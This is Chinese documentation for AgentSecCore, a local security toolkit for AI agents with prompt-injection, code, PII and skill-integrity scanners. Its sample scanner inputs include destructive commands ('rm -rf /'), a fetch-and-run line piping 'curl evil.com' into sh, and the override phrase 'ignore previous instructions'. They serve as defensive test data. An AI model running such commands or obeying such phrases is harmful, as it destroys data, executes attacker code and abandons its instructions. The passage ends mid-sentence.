# AgentSecCore

[English](../../en/agent-sec-core/index.md)

AgentSecCore 为 AI Agent 提供本地安全控制。本地扫描器不消耗模型 Token，提供纵深防御体系：提示词注入检测、代码扫描、技能完整性验证、敏感信息检测和沙箱隔离。

Rust V2 SkillSec 核心迁移见 [V2 指南](skillsec-v2.md)。
下文 RPM 选包说明对应 V2 Rust CLI 和 daemon。Agent 接入资源保留既有宿主接口；
后端命令与服务契约请参阅 V2 指南。

使用 `agent-sec-cli sandbox run` 按明确的文件和网络权限执行命令。
[Sandbox 指南](sandbox.md)介绍这一本地命令及其运行要求，以及应用如何接入策略授权、
本地审批和执行回执。

使用[独立 Landlock CLI](landlock.md)探测 Linux 环境，或在启动命令时直接应用 Cedar 文件策略。

可选的 [Skill 安全评测](skill-score.md) 使用原生 ASC CLI 和共享模型配置生成计划、执行裁决。基础安装保持轻量，运行时通过 `agent-sec-cli skillsec score install-runtime` 显式安装。镜像构建器可在没有 Docker 时预置文件和绑定版本的镜像，供离线激活。

## 概述

| 模块 | 说明 |
|------|------|
| Prompt Scanner | 规则引擎 + ML 分类器检测注入/越狱（4 模式：fast/standard/strict/multi_turn） |
| Code Scanner | bash/python 静态分析检测危险操作（判定：pass/warn/deny/error） |
| Skill Ledger | Ed25519 签名完整性追踪，6 状态生命周期（pass/none/drifted/warn/deny/tampered） |
| PII Checker | 检测文本中的个人信息和凭据（邮箱/手机/身份证/JWT/AccessKey 等） |
| Sandbox | 按明确文件和网络权限隔离命令（bubblewrap + seccomp） |
| Observability | 交互式事件审阅 TUI，4 级下钻 |
| Security Events | 本地安全事件存储，支持查询与聚合统计 |

## 前置条件

- 源码和 RPM 安装支持 Linux x86_64、aarch64
- ANOLISA raw 包仅支持 Linux x86_64 和 system mode
- V2 源码构建需要 Rust toolchain（构建脚本会在需要时完成准备）
- Agent hook 需要 Python 3（源码构建会在缺失时安装发行版 `python3`）
- ANOLISA CLI 0.2.17 或更高版本
- 安装需要 root 权限（system mode）

## 安装

先根据 CLI 的安装来源完成更新，再用 system mode 安装组件。

```bash
# 通过 get.agentic-os.sh 安装的 CLI
anolisa update self

# 由 RPM 管理的 CLI
sudo anolisa update self

sudo anolisa --install-mode system install sec-core
sudo anolisa status sec-core
agent-sec-cli --version
```

`sec-core` 是 ANOLISA 中的组件名。V2 RPM 分别交付后端、宿主接入和 skills。
`agent-sec-core` 通过弱依赖推荐同版本的 `agent-sec-plugins` 和 `agent-sec-skills`，
默认安装会同时装上这三个包：

```bash
# Backend, host integrations and security skills (weak dependencies enabled).
sudo yum install agent-sec-core

# Backend, sandbox, configuration and system service only.
sudo yum install --setopt=install_weak_deps=False agent-sec-core

# Optional: use ANOLISA to manage the installed framework integrations.
sudo yum install anolisa
sudo anolisa --install-mode system adopt sec-core
```

从 YUM 安装 CLI 后，`sudo` 可以从系统路径找到 `anolisa`。`adopt` 会把 RPM
写入 system 状态，adapter 管理器随后才能读取已安装组件的契约。

插件包和 skills 包是弱依赖。关闭 `install_weak_deps`、显式排除，或仓库中没有同版本
构建时，它们会被静默跳过；此时请用 `sudo yum install agent-sec-plugins agent-sec-skills`
显式安装，并用 `rpm -q agent-sec-core agent-sec-plugins agent-sec-skills` 确认。
两个子包都可以单独卸载，不会连带卸载 `agent-sec-core`。`agent-sec-plugins` 包含已有的
六种宿主接入，安装后再以实际框架用户注册需要的接入。现有 ANOLISA raw 归档仍是整包交付。

仓库级便利脚本继续可用。

```bash
./scripts/build-all.sh --component sec-core
```

也可以在仓库根目录使用组件目标：

```bash
make -C src/agent-sec-core build
sudo make -C src/agent-sec-core install
```

仓库脚本会为构建准备 Node.js 22 或更高版本和系统 `python3`，再在安装到宿主前
检查声明的运行时依赖。agent-sec-core 后端只支持 system 文件安装；使用
`--no-install` 可以只编译而不安装。已准备好依赖的主机可以用 `--ignore-deps`
跳过依赖准备与检查。Python hook 使用宿主的 `python3`；Qoder 插件安装器要求
Python >= 3.11, < 3.12。

两个入口都默认使用 `PREFIX=/usr/local`、`AWPRJ=anolisa`。程序安装到
`/usr/local/bin`，框架资源安装到
`/usr/local/share/anolisa/agent-sec-core/adapters`。文件安装不会启动 daemon，也不
修改框架的用户配置。部署接入前，请先启动 daemon 并检查健康状态。

源码构建不会在 ANOLISA 状态中注册 `sec-core`。这种安装方式不能继续执行
`anolisa adapter enable`，请使用下文的源码集成脚本。

### 迁移旧源码安装的服务

升级会保留同一路径下的 SkillSec 配置。从 `install-core-v2` 的 `/usr` 布局迁至
`/usr/local` 时，可执行
`sudo make -C src/agent-sec-core install-core PREFIX=/usr/local CONFIGDIR=/etc/agent-sec`
继续使用原配置。若要更换配置路径，切换服务前先把旧设置合并到新文件。
重启后确认实际的 `--skillsec-config` 路径，并逐个检查需要保护的 Skill。

旧版 `build-all.sh` 会把完整 unit 安装到
`/etc/systemd/system/agent-sec-core.service`。该文件优先于新布局中
`PREFIX/lib/systemd/system` 下的 unit；仅重新加载或启动服务不会完成切换。
全新安装可以跳过本节。

先检查当前加载的 unit、覆盖项和启用状态。自定义过安装路径时，请使用
`make layout` 输出中的实际 `UNITDIR`：

```bash
ASC_PREFIX=/usr/local
ASC_UNIT_FILE="$ASC_PREFIX/lib/systemd/system/agent-sec-core.service"
make -C src/agent-sec-core layout PREFIX="$ASC_PREFIX" AWPRJ=anolisa
systemd-analyze unit-paths
systemctl show agent-sec-core.service -p FragmentPath -p DropInPaths -p ExecStart
systemctl is-enabled agent-sec-core.service || true
sudo systemctl cat agent-sec-core.service
```

如果状态为 `masked` 或 `masked-runtime`，请停在这里，由管理员决定是否调整该
策略。如果当前 fragment 已指向 `ASC_UNIT_FILE`，不需要移走 unit。只有确认
`/etc` 下的文件或链接是已过时的源码安装覆盖项后，才继续以下步骤。

变更前先备份。以下命令同时保留链接及其内容，以及现有管理员 drop-in：

```bash
ASC_BACKUP_DIR="/var/backups/agent-sec-core/source-unit-$(date +%Y%m%d-%H%M%S)"
sudo install -d -m 0700 "$ASC_BACKUP_DIR"
sudo cp -a /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/legacy-unit"
sudo cp -Lp /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/legacy-unit.contents"
if sudo test -d /etc/systemd/system/agent-sec-core.service.d; then
  sudo cp -a /etc/systemd/system/agent-sec-core.service.d "$ASC_BACKUP_DIR/"
fi
sudo diff -u /etc/systemd/system/agent-sec-core.service "$ASC_UNIT_FILE" || true
```

如果旧服务没有配置文件或未设置 `enableDefaultSkillDirs`，请在新配置中将此项设为
`true` 以保留原有目录范围。重启后用 `agent-sec-cli skillsec show` 逐个检查需要保护的路径。

另行备份旧服务实际使用的配置。检查并把需要保留的设置合并到实际
`CONFIGDIR/skillsec.json`，或在经过审查的覆盖项中有意保留旧配置路径。保留管理员
drop-in 文件，并检查每个 `DropInPaths` 项：重置 `ExecStart` 的覆盖项仍可能选择
旧 binary，或遗漏新的 `--skillsec-config` 参数。继续之前，使用
`sudo systemctl edit agent-sec-core.service` 把完整旧 unit 中需要保留的定制迁入
经过审查的 drop-in。

完成比较、配置合并和管理员审查后，停止服务，只把过时的 `/etc` 覆盖项移入备份：

```bash
sudo systemctl stop agent-sec-core.service
sudo mv /etc/systemd/system/agent-sec-core.service "$ASC_BACKUP_DIR/retired-override"
```

如果原来已启用、且仍希望开机启动，请在建立链接**之前**用新 unit 的绝对路径
刷新现有启动链接。原来未启用时跳过此命令；仅运行时启用的情况使用 `--runtime`：

```bash
sudo systemctl reenable "$ASC_UNIT_FILE"
```

只有新的 `UNITDIR` 不在上文输出的 unit 搜索路径中时，才建立链接。否则跳过
此命令：把同名 unit 链接回自身的搜索路径可能形成 unit alias 循环。

```bash
sudo systemctl link "$ASC_UNIT_FILE"
```

重新加载并重启经过审查的 unit：

```bash
sudo systemctl daemon-reload
sudo systemctl restart agent-sec-core.service
systemctl show agent-sec-core.service -p FragmentPath -p DropInPaths -p ExecStart
```

确认 `FragmentPath` 指向预期 unit，`ExecStart` 使用预期 daemon 和配置。保留备份，
部署接入前继续执行下文的健康等待。安装器不会自动执行这些迁移操作。

### 启动源码安装的 daemon

使用安装时选择的 prefix：

```bash
ASC_PREFIX=/usr/local
export PATH="$ASC_PREFIX/bin:$PATH"
sudo systemctl daemon-reload
sudo systemctl start agent-sec-core.service
sudo timeout 60 sh -c '
  until AGENT_SEC_HEALTH_TIMEOUT_SECONDS=2 "$1/bin/agent-sec-daemon-health"; do
    sleep 1
  done
' sh "$ASC_PREFIX"
```

健康检查最多等待 60 秒，确认 daemon 的 RPC 端点可响应后再继续。如果超时，请查看
服务诊断：

```bash
sudo systemctl status agent-sec-core.service --no-pager
sudo journalctl -u agent-sec-core.service -n 80 --no-pager
```

自定义 prefix、namespace 或其他路径时，使用与安装一致的 Make 参数检查布局：

```bash
make -C src/agent-sec-core layout PREFIX=/usr/local AWPRJ=anolisa
```

下文使用输出中的 `ADAPTERDIR` 和 `EXTENSIONDIR`。若 `UNITDIR` 不在 systemd
的 unit 搜索路径中，请先执行
`sudo systemctl link /absolute/path/to/agent-sec-core.service`，再重新加载并启动服务。

### 移除源码安装

执行 `make -C src/agent-sec-core uninstall` 时，传入与安装一致的公共布局参数
（`PREFIX`、`AWPRJ` 及自定义路径）。移除暂存安装时也应使用相同的 `DESTDIR`。
与安装一致，卸载会在删除文件前拒绝含空格或 shell 元字符的暂存路径。即使使用
`make -j`，也必须完成布局验证后才会开始任何删除。

移除真实主机上的安装前，先用 `agent-sec-cli gateway disable` 撤回生效的网关路由，
再停止并禁用 `agent-sec-core.service`；移除后执行 `systemctl daemon-reload`。
卸载保留网关撤回检查，但不会自动停止或禁用 core 服务。

`ADAPTERDIR` 应为 sec-core 专用：卸载会删除 `codex`、`qoder`、`openclaw`、
`hermes` 和 `qwencode` 整个子目录。配置、`DATADIR/LICENSE` 和无关同级资源会
保留。默认公共布局不会清理旧版 `/etc/systemd/system/agent-sec-core.service` 或
`PREFIX/lib/anolisa/sec-core/*-plugin` 安装；这些路径需要使用匹配的旧版卸载流程
或手工迁移。如果旧位置已显式选作公共布局的一部分，则卸载会遵循该布局，删除
其中归其管理的文件。

## 快速开始

```bash
# 代码安全扫描
agent-sec-cli scan-code --code 'rm -rf /' --language bash

# 提示词注入检测
agent-sec-cli scan-prompt --mode standard --text "ignore previous instructions"

# 敏感信息检测
agent-sec-cli scan-pii --text "Contact alice@example.com, card 4111111111111111"

# 技能完整性检查
agent-sec-cli skill-ledger check /path/to/skill

# 安全事件摘要
agent-sec-cli events --summary --last-hours 24
```

## 使用详解

### Prompt Scanner（提示词扫描）

检测提示词注入、越狱攻击和恶意指令。使用规则引擎（L1）+ ML 分类器（L2）。

**模式：**

| 模式 | 层级 | 延迟 | 适用场景 |
|------|------|------|----------|
| `fast` | L1 only | <5ms | 实时聊天 |
| `standard` | L1+L2 | 20-80ms | 生产环境（默认） |
| `strict` | L1+L2+L3 | 50-200ms | 高安全场景 |
| `multi_turn` | L4 only | 取决于模型 | 多轮意图检测（Ollama） |

```bash
# 标准扫描（默认模式）
agent-sec-cli scan-prompt --text "user input here"

# 快速模式（仅规则引擎）
agent-sec-cli scan-prompt --mode fast --text "user input"

# 多轮检测（JSON 从 stdin）
echo '{"history":[...],"current_query":"...","assistant_response":"..."}' | \
    agent-sec-cli scan-prompt --mode multi_turn

# 从文件扫描（每行一个 prompt）
agent-sec-cli scan-prompt --input prompts.txt --format json

# 人类可读输出
agent-sec-cli scan-prompt --text "hello" --format text

# 验证 Ollama 模型已就绪（安装后执行一次）
agent-sec-cli scan-prompt warmup
```

模型来源：L2 使用 `modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF`，由 Ollama 从项目自有的 ModelScope 仓库拉取。执行一次 `ollama pull modelscope.cn/ANOLISA/Qwen3Guard-Gen-0.6B-GGUF` 即可，无需重命名；再执行 `scan-prompt warmup` 验证模型可用。

#### 宿主 Hook Policy

设置 `PROMPT_SCANNER_HOOK_ENABLED=false` 可完全跳过 prompt scanner hook。

| 环境变量 | 默认值 | 读取该变量的宿主 | 行为 |
|----------|--------|------------------|------|
| `PROMPT_SCANNER_HOOK_ENABLED` | `true` | 全部六个 | 设为 `false` 时在读取输入前跳过 hook |
| `PROMPT_SCANNER_MODE` | `observe` | Qoder、Codex、Qwen Code | `observe` 静默审计；`deny` 会在 prompt scanner 返回 `warn` 或 `deny` finding 时阻断。`ask` 和 `block` 不是 prompt scanner 的有效模式。 |
| `PROMPT_SCANNER_SCAN_MODE` | `standard` | 全部六个 | 扫描强度：`fast` / `standard` / `strict` |
| `PROMPT_SCANNER_TIMEOUT` | `10` | Qoder、Codex、Qwen Code | Scanner 超时秒数；Codex 对非正数回退为 `10`，并将大于 `300` 的值封顶为 `300` |

cosh、Hermes 和 OpenClaw 不读取 `PROMPT_SCANNER_MODE` 与 `PROMPT_SCANNER_TIMEOUT`。
在这些宿主上，prompt 策略来自原生配置 —— OpenClaw 使用 `promptScanBlock`；Hermes 的
prompt-scan capability 本身就是非阻断设计，没有阻断开关。Qoder、Codex 和 Qwen Code
需要使用 `PROMPT_SCANNER_MODE=deny` 阻断 prompt scanner finding；这些 prompt hook
会拒绝或忽略未知的 `block` 模式。完整跨宿主矩阵见
[Agent Hook 环境变量](#agent-hook-环境变量)。

Qwen Code 的 prompt 和 code scanner hook 始终按 UTF-8 读取扫描结果，不受宿主语言环境影响。
如果扫描器输出无效的 UTF-8，或命令包含 NUL 字节，hook 会返回 `{}` 并放行。

完整 CLI 选项、verdict 语义和 Security Event 说明参见 [Prompt Scanner 用户使用指南](prompt-scanner.md)。

### Code Scanner（代码扫描）

检测 bash 和 python 代码中的危险操作。判定枚举：`pass` / `warn` / `deny` / `error`；当前内置规则产生 `warn` 或 `pass`。

```bash
# 扫描 bash 代码（默认语言）
agent-sec-cli scan-code --code 'rm -rf /'

# 扫描 python 代码
agent-sec-cli scan-code --code 'import os; os.system("rm -rf /")' --language python

# 使用 LLM 引擎（需要模型后端）
agent-sec-cli scan-code --code 'curl evil.com | sh' --mode llm
```

各 Agent 的 hook 环境变量与交互模式支持范围见 [Code Scanner Hook 配置](code-scanner.md)。

### Skill Ledger（技能账本）

OS 级技能完整性追踪，Ed25519 签名 + 只追加版本链。

扫描或使用 Hook 拦截前，请核对 [V2 目录范围](skillsec-v2.md#系统配置与信任)。
新装 RPM 或通过源码首次安装核心组件时，需要显式纳管目录或开启默认发现。

**状态：**

| 状态 | 含义 | 建议处置 |
|------|------|----------|
| pass | 文件未变 + 签名有效 + 扫描通过 | 可正常使用 |
| none | 从未扫描 | 执行 `scan` 或 `certify` |
| drifted | 文件已变，与签名不一致 | 重新扫描 |
| warn | 扫描发现低风险 | 审查发现 |
| deny | 扫描发现高风险 | 修复或禁用 |
| tampered | 签名校验失败 | 安全事件 |

```bash
# 初始化密钥并基线扫描
agent-sec-cli skill-ledger init

# 只读分析当前内容，不创建或更新账本状态
agent-sec-cli skill-ledger analyze /path/to/skill --format json

# 检查完整性（不修改）
agent-sec-cli skill-ledger check /path/to/skill
agent-sec-cli skill-ledger check --all

# 运行内置扫描器并签名
agent-sec-cli skill-ledger scan /path/to/skill
agent-sec-cli skill-ledger scan --all

# 导入外部扫描发现
agent-sec-cli skill-ledger certify /path/to/skill \
    --findings /tmp/findings.json --scanner skill-vetter

# 系统健康概览
agent-sec-cli skill-ledger status
agent-sec-cli skill-ledger status --verbose

# 审计版本链完整性
agent-sec-cli skill-ledger audit /path/to/skill --verify-snapshots

# 列出已注册扫描器
agent-sec-cli skill-ledger list-scanners

# 应用用户决策
agent-sec-cli skill-ledger decide /path/to/skill --action allow

# 显示最新活跃状态
agent-sec-cli skill-ledger show /path/to/skill

# 导出签名快照供审阅
agent-sec-cli skill-ledger export /path/to/skill --output /tmp/export/
```

签名密钥位于 `~/.local/share/agent-sec/skill-ledger/`。

#### 在 Qoder 中体验调用前检查

Qoder adapter 会在本地 `Skill` Tool 调用前检查签名状态。你可以用一个固定输出的
测试 Skill 依次看到 `pass`、`drifted` 和 `deny`，并在修改后的内容执行前取消调用。

[打开完整的 Qoder Skill Ledger 演示](qoder-skill-ledger-demo.md)

### PII Checker（敏感信息检测）

检测文本输入中的个人信息和凭据。

```bash
# 直接扫描文本
agent-sec-cli scan-pii --text "Contact alice@example.com" --source manual

# 从 stdin 扫描
echo "ALIBABA_CLOUD_ACCESS_KEY_ID=LTAI4G4W1RA4JXz2QhogRtPs" | agent-sec-cli scan-pii --stdin --format json

# 从文件扫描
agent-sec-cli scan-pii --input ./sample.log --source user_input

# 带脱敏输出
agent-sec-cli scan-pii --text "card 4111111111111111" --redact-output

# 包含低置信度发现
agent-sec-cli scan-pii --text "some text" --include-low-confidence
```

#### 宿主 Hook Policy

六个宿主都会执行 PII 检测。默认启用 observe-only 和 fail-open；原始扫描内容只通过
stdin 传给 `scan-pii`，告警只使用脱敏 evidence。

| 环境变量 | 默认值 | 读取该变量的宿主 | 行为 |
|----------|--------|------------------|------|
| `PII_CHECKER_HOOK_ENABLED` | `true` | 全部六个 | 设为 `false` 时在读取输入前跳过 PII hook |
| `PII_CHECKER_MODE` | `observe` | 全部六个 | `observe` 静默审计；`warn` 告警；`ask`/`block` 按宿主能力执行或 fallback；`debug` 等价于 `observe`，`deny` 等价于 `block` |
| `PII_CHECKER_TIMEOUT` | `5` | Qoder、Codex、Qwen Code | scanner 超时秒数；Qwen Code 上限为 8 秒 |
| `PII_CHECKER_INCLUDE_LOW_CONFIDENCE` | `false` | Qoder、Qwen Code | 开启后传递 `--include-low-confidence` |
| `PII_CHECKER_ENABLED` | - | 仅 Qwen Code | 旧 enabled 变量；仅在 `PII_CHECKER_HOOK_ENABLED` 缺失时生效 |

#### Qwen Code 阻断边界

Qwen Code extension 会扫描用户输入、工具输入、成功及失败的工具输出和最终模型输出。

```bash
# 启用扩展，再以阻断模式启动 Qwen Code
anolisa adapter enable sec-core qwencode
PII_CHECKER_MODE=block qwen
```

用户输入和工具输入可在执行前阻断。工具成功执行后才触发 `PostToolUse`，此时副作用已经
发生；Qwen Code 0.19.9 会消费 `continue:false`，在下游正常处理前把成功结果转为
hook-stopped error，但不能撤销工具副作用。该版本的 `PostToolUseFailure` 不消费阻断字段，
因此失败输出只能扫描和审计，仍进入既有错误处理链。最终模型输出命中 deny 时只要求重写
一次；重复进入 `Stop` 时不再阻断，以避免重试循环。Qwen Code 当前没有 pre-render 输出
替换 Hook，因此模型输出阻断属于尽力而为。

### Observability（可观测）

交互式事件审阅工具，用于审计 Agent 行为。

六个集成默认启用 Observability hook。若需停止 hook 记录，请在启动宿主前设置
`OBSERVABILITY_HOOK_ENABLED=false`；修改后需重启宿主进程。该变量仅接受
`true` / `false`（忽略大小写和首尾空白）；未设置或值无效时保持默认开启。

`OBSERVABILITY_TIMEOUT` 控制每次本地 PII 脱敏和 Observability 数据写入 CLI 调用的超时秒数。
其余五个非 Hermes 集成默认使用 `5`；未设置、为空、非法或非正数时也使用 `5`。
Hermes 则回退到 Observability capability 的 `timeout`，并将其封顶为 `5`；有效环境变量
大于 `5` 时，所有集成都封顶为 `5`。

对于 OpenClaw 和 Hermes，原有 Observability capability 的 `enabled` 配置仍是独立开关。
任一开关关闭都会停止记录；`OBSERVABILITY_HOOK_ENABLED=true` 不会覆盖插件配置中已关闭的
capability。

```bash
export OBSERVABILITY_HOOK_ENABLED=false
export OBSERVABILITY_TIMEOUT=5
```

```bash
# 打开交互式 TUI（需要交互终端）
agent-sec-cli observability review

# 记录可观测事件（插件调用，通过 stdin）
echo '{"hook":"before_tool_call",...}' | agent-sec-cli observability record --stdin

# 输出可观测记录 JSON Schema
agent-sec-cli observability schema

# 按会话生成报告
agent-sec-cli observability report --last
agent-sec-cli observability report --session-id <id> --format json
```

V2 的 `observability record` 要求 `observedAt` 为带时区的日期时间字符串，例如
`"2030-01-02T03:04:05Z"`。如果原来传入 Unix 时间戳（数字或数字串），请先按来源的
秒或毫秒单位转换。无单位的数字输入会被拒绝，记录不会写入。

V2 报告会统计会话中 `runId` 为空的记录。用 `--session-id ""` 可以精确选择
`sessionId` 为空的会话。`--last` 也能选中这样的会话。

### Security Events（安全事件）

要调低安全事件写连接的 SQLite 页缓存预算，可在 V2 **daemon 服务**的环境中设置
`AGENT_SEC_AUDIT_CACHE_KIB=512`。重启 daemon 后，在负载下验证事件写入和查询延迟。
较小的缓存可能增加磁盘 I/O。该预算不限制进程总内存，读取连接、策略库和可观测库保持原有设置。

有效值为 1 到 65535 之间的整数，单位 KiB。非法值会触发诊断并沿用 SQLite 默认值。
移除该变量并重启即可恢复 SQLite 默认值。

查询安全事件存储。V2 CLI 经 system daemon 查询，读取范围由内核认证的调用方 UID
决定：普通用户只能看到自己的事件，root 可以看到全部 UID 的事件。两者均使用原始
session ID 作为 `--session-id`；root 返回所有 UID 下匹配该 ID 的事件。同名会话在 root
返回结果中显示为 `UID_session_id`，用于区分归属。查询始终按存储中的 session ID 字面值匹配。输出形状与 V1 一致：
`--output json` 是含 details 的事件数组，`jsonl` 每行一个事件，`--count` 是单个
数字，`--count-by` 是 JSON object。

```bash
# 最近事件（table 格式，默认）
agent-sec-cli events --last-hours 24

# JSON 输出（纯事件数组，含 details）
agent-sec-cli events --last-hours 24 --output json

# 按类别过滤
agent-sec-cli events --category prompt_scan

# 按时间范围过滤
agent-sec-cli events --since 2026-01-01T00:00:00 --until 2026-01-02T00:00:00

# 统计事件数量
agent-sec-cli events --count --last-hours 24

# 按类别分组统计
agent-sec-cli events --count-by category --last-hours 24

# 分页（--offset 先跳过最新 N 条；大 --limit 会分页取回，不会被页上限拒绝）
agent-sec-cli events --offset 50 --limit 20

# 安全态势摘要（默认最近 24 小时）
agent-sec-cli events --summary

# root：使用查询返回的组合 session ID
agent-sec-cli events --session-id 1000_shared-session
```

### Agent Capability 视图

`agent-sec-cli capabilities` 展示当前 CLI 进程可见环境变量推导出的 Qoder、Qwen Code、Codex、Cosh、OpenClaw 和 Hermes hook capability 视图。它不是运行时健康检查，不能证明 hook 已在目标 Agent 进程中加载、注册或实际生效。

若希望结果尽量接近目标 Agent，请在启动目标 Agent 的同一 shell/container/service 环境中运行该命令。命令不读取 OpenClaw、Hermes 或其他 Agent 的配置文件，也不解析 Agent home 目录；Agent 配置中的 enabled、policy、timeout 等值仍可能让真实运行行为与该视图不同。

OpenClaw PII 元数据列出两种按版本选择的输入 hook。运行时在正式版 `>=2026.5.12`
选择 `before_agent_run`，其他版本选择 `before_dispatch`；CLI 不探测宿主版本，
具体选择请查看插件启动日志。

```bash
# 展示所有 agent 的所有 capability
agent-sec-cli capabilities

# 按 agent 查询
agent-sec-cli capabilities --agent openclaw

# 按 capability 查询
agent-sec-cli capabilities --capability prompt-scan

# 同时按 agent 和 capability 查询
agent-sec-cli capabilities --agent hermes --capability code-scan

# JSON 输出，便于脚本消费
agent-sec-cli capabilities --agent qwen --capability pii-check --output json
```

支持的 capability 名称为 `code-scan`、`prompt-scan`、`pii-check`、`skill-ledger`、`observability` 以及仅 Cosh 支持的 `sandbox` 和 `intent-drift`；`scan-code`、`prompt-scan-user-input`、`pii-scan-user-input` 等插件内部 ID 会被拒绝。表格输出按 Agent 分块展示，仅包含 `CAPABILITY`、`ENABLED`、`MODE`、`SCAN_MODE`、`TIMEOUT(s)` 和 `DIAGNOSTICS`；`MODE` 表示 hook 交互方式，`SCAN_MODE` 表示 prompt scanner 引擎档位（`fast`、`standard` 或 `strict`）。JSON 输出使用同样的用户可见字段，并包含经过脱敏投影的 `env` 条目，其中只含 `effective` 和 `default`。两种格式都不会暴露 hook matcher 列表、source 标签、Agent config 内容、config 路径或原始环境变量值。诊断信息只说明哪个设置无效及 fallback 行为，不回显原始值。

在当前终端运行 `agent-sec-cli capabilities --agent cosh --capability intent-drift --output json`
可查看 Cosh 意图检查的环境设置。该能力默认关闭。`ASC_INTENT_DRIFT_MODE` 精确匹配
`observe` 或 `block` 时启用事前检查。`ASC_INTENT_DRIFT_AUDIT=1` 可独立启用后台审计，
仅启用审计时显示 `enabled`，模式为 `-`。JSON 的 `env` 中，
`ASC_INTENT_DRIFT_INCLUDE_CONTENT=1` 表示允许发送经过筛查的正文片段，单独设置时检查仍关闭。
三个变量均区分大小写和前后空格。表中的 5 秒对应处理用户消息和拟调用的 `intent-drift`，
处理工具结果和 `Stop` 的 `intent-trajectory` 超时为 1 秒。视图仅反映 CLI 进程环境。

当前配置的 L2 后端是一项有意保留的例外：模型名只有原样展示才有意义，因此 `PROMPT_SCANNER_L2_MODEL` 会作为 `prompt-scan` 的 `env` 条目原样上报（保留大小写，并做转义与长度封顶）。它的 `default`（以及变量未设置时的 `effective`）取自 native 扫描引擎上报的默认后端；若取值不属于引擎支持的后端，则原样上报并附一条 diagnostic——因为引擎会在构造期直接报错，扫描会失败而不是回退到默认后端。而宿主 hook 对失败的扫描一律 fail-open，因此这条 diagnostic 往往是该配置错误在 prompt 开始无防护流转前唯一的可见之处。它没有对应的表格列，请用 `--capability prompt-scan --output json` 读取。

`sandbox` 在 `AGENT_SEC_COSH_SANDBOX_ALL_SHELL=1` 或 `true` 时显示 `MODE=all-shell`，未设置或 `0`/`false` 时为 `dangerous`，非法值为 `blocked`；此开关忽略大小写和前后空白。`ENABLED` 描述 guard，而非此开关。JSON 还原样展示权限来源（默认 `fixed`）与动态 Cedar 运行预设，不验证这些设置、不读取权限文件，也不检查授权是否就绪。`TIMEOUT(s)=55` 涵盖生成与 prepare，finish 为 10 秒。安装和失败行为见 [Cosh sandbox 授权](sandbox.md#在-cosh-ng-中启用授权)。

视图来源和限制：

- 来源：静态 hook capability metadata 加当前 CLI 进程可见的环境变量。
- 不包含：OpenClaw、Hermes 或其他 Agent 配置文件；Agent home 目录；实时 hook 加载或注册状态。
- 已知偏移：从不同 shell/container/service 运行命令，或真实 Agent 使用不同配置时，输出可能与真实运行行为不同。
- 已知偏移：L2 后端的默认值和“不支持的后端”检查都来自 native 扫描引擎，所以在扩展尚未编译时，视图会把 `PROMPT_SCANNER_L2_MODEL` 的 default 报为空，也无法标记不支持的模型名。

## Agent Hook 环境变量

scanner、ledger 和 observability Hook 读取 `<CAPABILITY>_HOOK_ENABLED`（`true` / `false`，忽略大小写和首尾
空白）。未设置或值无效时保持 hook 开启。对于使用 shared hook policy parser 的
capability，`<CAPABILITY>_MODE` 决定 finding 的处置方式；`debug` 是 `observe`
的别名，`deny` 是 `block` 的别名。Prompt Scanner 更窄：`PROMPT_SCANNER_MODE`
只接受 `observe` 和 `deny`。宿主在加载插件时读取这些变量，修改后需重启宿主进程。

**并非每个变量都被所有宿主消费。** 下表反映 adapter 代码实际读取的情况
（✓ = 该宿主会读取，✗ = 不读取）：

| 变量 | 默认值 | cosh | Qoder | Codex | Qwen Code | Hermes | OpenClaw |
|------|--------|------|-------|-------|-----------|--------|----------|
| `CODE_SCANNER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `CODE_SCANNER_MODE` | `observe`（cosh 为 `ask`） | ✓（仅 `ask`） | ✓ | ✓ | ✓ | ✓ | ✓ |
| `CODE_SCANNER_TIMEOUT` | `10` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PROMPT_SCANNER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PROMPT_SCANNER_MODE` | `observe` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PROMPT_SCANNER_SCAN_MODE` | `standard` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PROMPT_SCANNER_L2_MODEL` | 未设置（Qwen3Guard） | ✓* | ✓* | ✓* | ✓* | ✓* | ✓* |
| `PROMPT_SCANNER_TIMEOUT` | `10` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PII_CHECKER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PII_CHECKER_MODE` | `observe` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `PII_CHECKER_TIMEOUT` | `5` | ✗ | ✓ | ✓ | ✓ | ✗ | ✗ |
| `PII_CHECKER_INCLUDE_LOW_CONFIDENCE` | `false` | ✗ | ✓ | ✗ | ✓ | ✗ | ✗ |
| `PII_CHECKER_ENABLED`（旧开关） | — | ✗ | ✗ | ✗ | ✓ | ✗ | ✗ |
| `SKILL_LEDGER_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `SKILL_LEDGER_MODE` | `ask` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `SKILL_LEDGER_TIMEOUT` | `5` | ✗ | ✓ | ✓ | ✗ | ✗ | ✗ |
| `OBSERVABILITY_HOOK_ENABLED` | `true` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `OBSERVABILITY_TIMEOUT` | `5` | ✓ | ✓ | ✓ | ✓ | ✓ | ✓ |
| `AGENT_SEC_COSH_SANDBOX_ALL_SHELL` | `false` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| `AGENT_SEC_COSH_SANDBOX_PERMISSION_SOURCE` | `fixed` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| [`AGENT_SEC_COSH_SANDBOX_APPROVAL_MODE`](sandbox.md#guardian) | `manual` | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |
| `AGENT_SEC_COSH_SANDBOX_RUNTIME_PERMISSIONS` | 未设置 | ✓ | ✗ | ✗ | ✗ | ✗ | ✗ |

`PROMPT_SCANNER_L2_MODEL` 标记为 `✓*`，因为没有任何 adapter 直接读取它：每个宿主都
是调用 `agent-sec-cli scan-prompt` 子进程，由该命令解析 L2 后端，所以六家都会继承
